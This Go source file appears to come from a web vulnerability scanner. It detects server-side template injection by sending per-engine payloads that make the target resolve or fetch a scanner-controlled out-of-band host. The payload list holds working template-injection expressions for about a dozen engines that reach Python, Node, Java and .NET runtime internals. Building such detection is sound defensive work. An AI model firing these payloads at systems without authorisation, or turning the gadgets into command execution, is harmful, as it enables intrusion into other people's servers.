package ssti

import (
	"context"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

// oobPayload is a template expression, in one engine's syntax, that looks
// an out-of-band host ({h}) up: a DNS query (or, where the engine's
// language has no lookup a template reaches, an HTTP request to it), and
// nothing else: no command, no file.
type oobPayload struct {
	engine, lang, tmpl string
}

// oobPayloads are tried as values appended to the input (as the shown
// payloads are), each with a host of its own, so the one looked up names
// the engine.
var oobPayloads = []oobPayload{
	// Python
	{"Jinja2", "python", "{{lipsum.__globals__.__builtins__.__import__('socket').gethostbyname('{h}')}}"},
	{"Jinja2", "python", "{{self.__init__.__globals__.__builtins__.__import__('socket').gethostbyname('{h}')}}"},
	{"Mako", "python", "${__import__('socket').gethostbyname('{h}')}"},
	{"Tornado", "python", "{{__import__('socket').gethostbyname('{h}')}}"},
	// PHP
	// map calls the function with the value and its key: gethostbyname
	// refuses a second argument, file_get_contents takes it (a flag).
	{"Twig", "php", "{{['http://{h}/']|map('file_get_contents')|join}}"},
	{"Smarty", "php", "{gethostbyname('{h}')}"},
	// Node.js
	{"Nunjucks", "node", "{{range.constructor(\"return global.process.mainModule.require('dns').lookup('{h}',function(){})\")()}}"},
	{"EJS", "node", "<%= global.process.mainModule.require('dns').lookup('{h}',()=>{}) %>"},
	{"Pug", "node", "#{global.process.mainModule.require('dns').lookup('{h}',()=>{})}"},
	// Ruby
	{"ERB", "ruby", "<%= require 'resolv'; Resolv.getaddress('{h}') %>"},
	{"Ruby interpolation (Slim, Haml)", "ruby", "#{require('resolv');Resolv.getaddress('{h}')}"},
	// Java
	{"FreeMarker", "java", "${\"freemarker.template.utility.ObjectConstructor\"?new()(\"java.net.URL\",\"http://{h}/\").openStream()}"},
	{"Velocity", "java", "#set($x='')$x.class.forName('java.net.InetAddress').getByName('{h}')"},
	{"Thymeleaf (Spring EL)", "java", "${T(java.net.InetAddress).getByName('{h}')}"},
	{"Thymeleaf (preprocessed)", "java", "__${T(java.net.InetAddress).getByName('{h}')}__::.x"},
	{"Pebble, Jakarta EL", "java", "{{\"\".getClass().forName(\"java.net.InetAddress\").getByName(\"{h}\")}}"},
	// .NET
	{"Razor", "dotnet", "@(System.Net.Dns.GetHostEntry(\"{h}\"))"},
}

// oobTest sends each engine's lookup payload, with a host of its own, the
// engines the stack rules out left out. A template rendered where its
// output never shows (an email, a log, a background job) still makes the
// server look the host up. Without an out-of-band session, nothing is
// sent.
func oobTest(ctx context.Context, env *engine.Env, p inject.Point, profile *stack.Profile) {
	if env.Settings.OOB == nil {
		return
	}
	pr := facts.Survival(ctx, env, p)
	for _, op := range oobPayloads {
		if ctx.Err() != nil {
			return
		}
		if ex, _ := profile.Excludes(stack.Language, op.lang); ex {
			continue
		}
		if removed(pr, op.tmpl) {
			continue
		}
		sent := &inject.OOBProbe{}
		var payload string
		eng := op.engine
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{
				RuleID: rule, Confidence: inject.OOBConfidence(is),
				Location: finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: p.Name, ParameterIn: string(p.Location)},
				Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"engines": eng}),
			}, true
		})
		if !ok {
			return
		}
		payload = strings.ReplaceAll(op.tmpl, "{h}", host)
		req, err := p.Build(ctx, payload, inject.Append)
		if err != nil {
			continue
		}
		if ex, err := env.HTTP.Do(req); err == nil {
			sent.Sent(ex)
		}
	}
}

// removed reports whether the input loses a character a payload's syntax
// needs (its first three characters: the opening of the expression).
func removed(pr *facts.Probed, tmpl string) bool {
	if pr == nil {
		return false
	}
	for i := 0; i < len(tmpl) && i < 3; i++ {
		if pr.InputRemoved(tmpl[i]) {
			return true
		}
	}
	return false
}
